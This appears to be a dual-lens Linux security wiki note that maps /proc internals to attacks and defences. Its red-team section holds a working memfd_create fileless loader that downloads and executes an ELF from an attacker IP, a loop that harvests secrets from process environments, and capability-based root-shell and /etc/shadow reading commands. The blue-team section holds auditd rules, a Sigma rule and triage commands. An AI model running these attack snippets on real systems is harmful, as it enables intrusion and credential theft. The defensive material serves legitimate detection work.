---
title: "Linux Process & System Internals Command Map"
aliases:
  - "Linux Internals Map"
  - "System Internals Command Map"
  - "Kernel Observability & Process Triage"
tags:
  - linux/internals
  - kernel/proc
  - system-admin/diagnostics
  - red-team/memory-injection
  - blue-team/auditd
  - mitre/t1057
  - mitre/t1055
date_created: 2026-09-26
last_modified: 2026-09-27
status: evergreen
classification: public
summary: "Dual-lens Linux kernel observability guide covering /proc filesystem exploitation, fileless memfd_create execution, process masquerading, auditd rules, and eBPF detection telemetry."
---

<!-- BREADCRUMB -->
<div style="font-family: monospace; font-size: 11px; color: #4d6980; margin-bottom: 12px; letter-spacing: 0.5px;">
  The Codex / [[01 - Offensive Security/The Codex Neural Hub|01 - Offensive Security]] / <span style="color: #00f0ff;">Linux Process Internals</span>
</div>

<div class="cyber-bar-header">
  <div class="cyber-bar-left">
    <div class="cyber-bar-breadcrumb">[SYS_KERNEL // LINUX_OBSERVABILITY_v6.18 // T1057]</div>
    <h1 class="cyber-bar-title">Linux Process &amp; System Internals Command Map</h1>
  </div>
  <div class="cyber-bar-right">
    <span class="hud-badge badge-cyan">KERNEL: 6.18+</span>
    <span class="hud-badge badge-neon">DUAL-LENS: ACTIVE</span>
  </div>
</div>

<div class="glass-box" style="margin: 18px 0;">
  <div class="glass-header">
    <span class="glass-title">
      <span class="pulse-dot"></span> LINUX KERNEL OBSERVABILITY // INTERNALS MAP
    </span>
    <span class="hud-badge badge-cyan">SUBSYSTEM TELEMETRY</span>
  </div>
  <div class="hud-grid">
    <div class="hud-card">
      <div class="hud-label">PRIMARY INTERFACE</div>
      <div class="hud-value">/PROC &amp; /SYS VIRTUAL FS</div>
    </div>
    <div class="hud-card">
      <div class="hud-label">ISOLATION PRIMITIVES</div>
      <div class="hud-value">NAMESPACES &amp; CGROUPS</div>
    </div>
    <div class="hud-card">
      <div class="hud-label">IPC CHANNELS</div>
      <div class="hud-value">UNIX SOCKETS / PIPES</div>
    </div>
    <div class="hud-card">
      <div class="hud-label">DEFENSE SENSORS</div>
      <div class="hud-value"><span class="hud-badge badge-neon">AUDITD / EBPF</span></div>
    </div>
  </div>
</div>

> [!theory] The Core Linux Architecture Mental Model
> **Linux exposes kernel state as pseudo-files.** The kernel does not conceal state behind proprietary black-box APIs; active process structures, physical memory mappings, open socket file descriptors, and hardware capabilities are directly addressable via `/proc`, `/sys`, and system calls. For offensive operators, `/proc` is an interactive memory debugger; for defenders, it is an immutable audit stream.

---

## 🗺️ Non-Mermaid Kernel Subsystem Topology

<div class="tactical-pipeline" style="margin: 20px 0;">
  <div class="pipeline-node is-active">
    <div class="pipeline-step-meta">
      <span class="pipeline-step-num">01</span>
      <span class="hud-badge badge-cyan">PROCESS</span>
    </div>
    <div class="pipeline-node-title">Process Subsystem</div>
    <div class="pipeline-node-desc">PID / PPID hierarchies, POSIX signal dispatchers, task structs, and thread schedulers.</div>
  </div>
  <div class="pipeline-arrow">➔</div>
  <div class="pipeline-node">
    <div class="pipeline-step-meta">
      <span class="pipeline-step-num">02</span>
      <span class="hud-badge badge-neon">VIRTUAL FS</span>
    </div>
    <div class="pipeline-node-title">VFS &amp; /proc Virtual FS</div>
    <div class="pipeline-node-desc">Direct pseudo-file access to memory maps (<code>maps</code>), open FDs (<code>fd/</code>), and environment strings.</div>
  </div>
  <div class="pipeline-arrow">➔</div>
  <div class="pipeline-node is-danger">
    <div class="pipeline-step-meta">
      <span class="pipeline-step-num">03</span>
      <span class="hud-badge badge-crimson">ISOLATION</span>
    </div>
    <div class="pipeline-node-title">Namespaces &amp; Cgroups</div>
    <div class="pipeline-node-desc">PID, Net, Mount, User isolation primitives foundational to [[02 - DevSecOps/Docker Roadmap|Docker Confinement]].</div>
  </div>
  <div class="pipeline-arrow">➔</div>
  <div class="pipeline-node is-violet">
    <div class="pipeline-step-meta">
      <span class="pipeline-step-num">04</span>
      <span class="hud-badge" style="background: rgba(176,38,255,0.2); border: 1px solid #b026ff; color:#b026ff;">AUDIT</span>
    </div>
    <div class="pipeline-node-title">eBPF &amp; Netfilter Engine</div>
    <div class="pipeline-node-desc">In-kernel bytecode tracing via <code>tracee</code> / <code>bpftrace</code> and stateful packet filtering.</div>
  </div>
</div>

---

# ⚔️ SECTION 01 // RED TEAM OPERATIONS
*Memory-Only Execution, /proc File Carving, Capabilities Abuse &amp; Process Spoofing*

### 1. Fileless Execution via `memfd_create`

Adversaries evade disk-based AV/EDR signatures by writing ELF payloads directly into anonymous RAM pages using the `memfd_create` syscall and executing them via `/proc/self/fd/`.

> [!code-red]
> ```python
> #!/usr/bin/env python3
> # In-Memory ELF Loader via memfd_create (Zero Disk Footprint)
> import ctypes, os, urllib.request
> 
> # MFD_CLOEXEC = 0x0001
> MFD_CLOEXEC = 1
> libc = ctypes.CDLL("libc.so.6")
> 
> # Invoke memfd_create(name, flags)
> fd = libc.memfd_create(b"kworker_cache", MFD_CLOEXEC)
> 
> # Fetch binary directly into RAM
> response = urllib.request.urlopen("http://10.10.14.88:8000/payload.elf")
> os.write(fd, response.read())
> 
> # Execute anonymously from /proc/self/fd/
> os.execv(f"/proc/self/fd/{fd}", ["kworker/0:1"])
> ```

### 2. Live `/proc/{PID}` Memory Carving & Secrets Extraction

When an unprivileged foothold is secured, `/proc` exposes sensitive tokens from processes executed by other local users:

| Virtual Endpoint | Data Exposed | Tactical Red Team Weaponization |
| :--- | :--- | :--- |
| **`/proc/{PID}/environ`** | Raw environment variables | Extracts cleartext `AWS_SECRET_ACCESS_KEY`, `DB_PASSWORD`, API tokens. |
| **`/proc/{PID}/cmdline`** | Exact command line flags | Discovers embedded passwords passed to scripts (e.g. `mysql -pSECRET`). |
| **`/proc/{PID}/maps`** | Memory address space & permissions | Pinpoints readable/executable (`r-xp` / `rwxp`) regions for shellcode injection. |
| **`/proc/{PID}/mem`** | Raw process virtual memory | Directly carve session tokens and credentials via `ptrace` or root read access. |
| **`/proc/{PID}/fd/`** | Open file descriptors & sockets | Accesses files that have been deleted from disk but remain open in memory. |

> [!code-purple]
> ```bash
> # 1. Extract environment variables from all accessible processes
> for p in /proc/[0-9]*; do
>     tr '\0' '\n' < "$p/environ" 2>/dev/null | grep -Ei "(pass|token|secret|key|auth)" && echo "[!] In PID: $p"
> done
> 
> # 2. Recover deleted staging payload from open file descriptor
> # If an adversary ran 'rm -f payload' while process was alive:
> cp /proc/<PID>/fd/3 /tmp/recovered_payload
> 
> # 3. Trace syscall activity and captured socket buffers in real-time
> strace -f -e trace=network,read,write -p <PID> 2>&1 | head -n 30
> ```

### 3. Linux Capabilities Privilege Escalation

Linux decomposes full root authority into granular capabilities (`man 7 capabilities`). Binaries granted excessive capabilities can be abused for instant root compromise.

> [!code-red]
> ```bash
> # Discover binaries with dangerous capabilities set
> getcap -r / 2>/dev/null
> 
> # Vector A: cap_setuid+ep on python or perl (Instant Root UID 0)
> /usr/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
> 
> # Vector B: cap_dac_read_search+ep on tar or custom binary (Read /etc/shadow)
> tar -cf shadow.tar /etc/shadow && tar -xf shadow.tar -O
> 
> # Vector C: cap_sys_admin+ep (Container escape or raw filesystem mount)
> # Abused via [[02 - DevSecOps/Docker Roadmap|Container Breakouts]]
> ```

---

# 🛡️ SECTION 02 // BLUE & PURPLE TEAM DEFENSE
*Auditd Daemon Rules, eBPF Syscall Telemetry, Unlinked Binary Triage &amp; Sigma Rules*

### 1. Dual-Lens System Call Telemetry

<div class="dual-lens-panel" style="margin: 18px 0;">
  <div class="lens-card lens-red">
    <div class="lens-header">
      <span>⚔️ ADVERSARY EXPLOIT VECTOR</span>
      <span class="hud-badge badge-crimson">T1055.009 // PROC MEM</span>
    </div>
    <div style="font-size: 12px; color: #e0f7ff; line-height: 1.5;">
      <strong>Fileless Memory Execution via memfd_create:</strong>
      <div style="margin-top: 6px; font-family: monospace; font-size: 11px; color: #ff0055; background: rgba(255,0,85,0.1); padding: 6px; border-radius: 4px;">
        fd = memfd_create("worker", 1); execv("/proc/self/fd/" + fd)
      </div>
      <p style="margin-top: 8px; font-size: 11px; color: #8faec5;">Executes malicious payloads directly from RAM without touching the physical disk or triggering filesystem write events.</p>
    </div>
  </div>
  <div class="lens-card lens-blue">
    <div class="lens-header">
      <span>🛡️ DEFENDER DETECTION SIGNATURE</span>
      <span class="hud-badge badge-cyan">AUDITD / EBPF / TRACEE</span>
    </div>
    <div style="font-size: 12px; color: #e0f7ff; line-height: 1.5;">
      <strong>Auditd Syscall Rule + Tracee eBPF Sensor:</strong>
      <div style="margin-top: 6px; font-family: monospace; font-size: 11px; color: #00f0ff; background: rgba(0,240,255,0.1); padding: 6px; border-radius: 4px;">
        -a always,exit -F arch=b64 -S memfd_create -k fileless_exec
      </div>
      <p style="margin-top: 8px; font-size: 11px; color: #8faec5;">Intercepts all kernel invocations of <code>memfd_create</code> and logs binary name, UID, and parent process context in <code>/var/log/audit/audit.log</code>.</p>
    </div>
  </div>
</div>

### 2. Linux Auditd Production Hardening Rules

> [!code-blue]
> ```bash
> # Add to /etc/audit/rules.d/audit.rules
> 
> # 1. Monitor invocation of memfd_create (Fileless Execution)
> -a always,exit -F arch=b64 -S memfd_create -F key=fileless_execution
> 
> # 2. Monitor ptrace system calls (Process Memory Injection / Dumping)
> -a always,exit -F arch=b64 -S ptrace -F key=process_injection
> 
> # 3. Detect modifications to /etc/sudoers and /etc/shadow
> -w /etc/sudoers -p wa -k identity_tampering
> -w /etc/shadow -p rwa -k credential_access
> 
> # 4. Detect execution from /dev/shm or /tmp
> -a always,exit -F arch=b64 -S execve -F dir=/dev/shm -k suspicious_tmp_exec
> -a always,exit -F arch=b64 -S execve -F dir=/tmp -k suspicious_tmp_exec
> ```

### 3. Production Sigma Rule: Suspicious Execution of Deleted Binary

> [!code-blue]
> ```yaml
> title: Execution of Deleted or Unlinked Binary via /proc
> id: 8d2c49a1-0f14-4e2b-a192-d345ef01a88b
> status: production
> description: Detects running processes where the executable path references '(deleted)', indicative of malware unlinking itself to hinder analysis.
> author: GHOST_NET Blue Team Lead
> references:
>   - https://attack.mitre.org/techniques/T1057/
>   - https://attack.mitre.org/techniques/T1070/
> tags:
>   - attack.defense_evasion
>   - attack.t1070
>   - attack.t1057
> logsource:
>   category: process_creation
>   product: linux
> detection:
>   selection:
>     Image|endswith: ' (deleted)'
>   condition: selection
> falsepositives:
>   - Package managers updating software while daemons are actively executing
> level: high
> ```

### 4. Triage Command Map for Incident Responders

<div class="term-card" style="margin: 18px 0;">
  <div class="term-topbar">
    <div class="term-dots">
      <span class="term-dot dot-red"></span>
      <span class="term-dot dot-yellow"></span>
      <span class="term-dot dot-green"></span>
    </div>
    <span class="term-title">responder@investigation:~# triage-processes</span>
    <span class="hud-badge badge-neon">AUDIT LIVE</span>
  </div>
  <div class="term-body">
    <span class="term-prompt">responder@forensics:~$</span> <span class="term-cmd">ls -la /proc/*/exe 2>/dev/null | grep "\(deleted\)"</span><br>
    <span style="color: #ff0055;">lrwxrwxrwx 1 www-data www-data 0 Sep 26 14:22 /proc/4128/exe -> /dev/shm/.kworker (deleted)</span><br>
    <span class="term-prompt">responder@forensics:~$</span> <span class="term-cmd">cat /proc/4128/cmdline | tr '\0' ' '</span><br>
    <span style="color: #00f0ff;">[kworker/0:1] -c 10.10.14.88:443</span><br>
    <span class="term-prompt">responder@forensics:~$</span> <span class="term-cmd">ls -l /proc/4128/fd</span><br>
    <span style="color: #05ffa1;">0 -> /dev/null | 1 -> socket:[89211] | 2 -> socket:[89211]</span>
  </div>
</div>

---

## 🔗 Neural Links & Context
* **Master Vault Hub:** [[01 - Offensive Security/The Codex Neural Hub|The Codex Neural Hub]]
* **Privilege Escalation:** [[01 - Offensive Security/Privilege Escalation|Local Privilege Escalation (Root UID 0)]]
* **Container Architecture:** [[02 - DevSecOps/Docker Roadmap|Docker Runtime Security &amp; Breakouts]]
* **Incident Triage:** [[00 - Incident Response/Nexus Incident|Nexus Incident Forensic Artifact Collection]]
* **Surface Baseline:** [[01 - Offensive Security/Attack Surface Telemetry & Threat Defense Nexus|Attack Surface Telemetry &amp; Threat Defense Nexus]]

---
## 🔗 Domain Connection
- [[01 - Offensive Security/Offensive Security|🥷 01 - Offensive Security]]
